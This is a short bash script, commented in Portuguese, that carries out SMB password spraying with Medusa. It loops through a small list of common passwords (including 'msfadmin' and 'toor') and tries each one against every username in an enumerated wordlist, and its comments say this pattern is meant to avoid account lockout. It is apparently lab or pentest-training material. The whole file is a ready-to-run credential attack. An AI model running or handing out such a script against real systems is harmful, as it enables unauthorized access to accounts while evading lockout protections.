#!/usr/bin/env bash
#
# Password spraying em SMB com Medusa: testa uma lista pequena de senhas
# comuns contra TODOS os usuários enumerados (ver enum_smb_usuarios.sh),
# uma senha de cada vez, para simular o comportamento de um ataque que
# evita o bloqueio de conta por tentativas repetidas no mesmo usuário.
#
# Uso: ./ataque_smb_spray_medusa.sh <IP_ALVO>
#
# Requer: medusa instalado (Kali Linux já traz por padrão).

set -euo pipefail

ALVO="${1:?Informe o IP do alvo. Uso: $0 <IP_ALVO>}"
USUARIOS="$(dirname "$0")/../wordlists/usuarios.txt"
SENHAS=(123456 password toor msfadmin admin123)

for senha in "${SENHAS[@]}"; do
  echo "== Password spraying SMB em $ALVO | senha testada: $senha =="
  medusa -h "$ALVO" -U "$USUARIOS" -p "$senha" -M smbnt -v 4
  echo
done
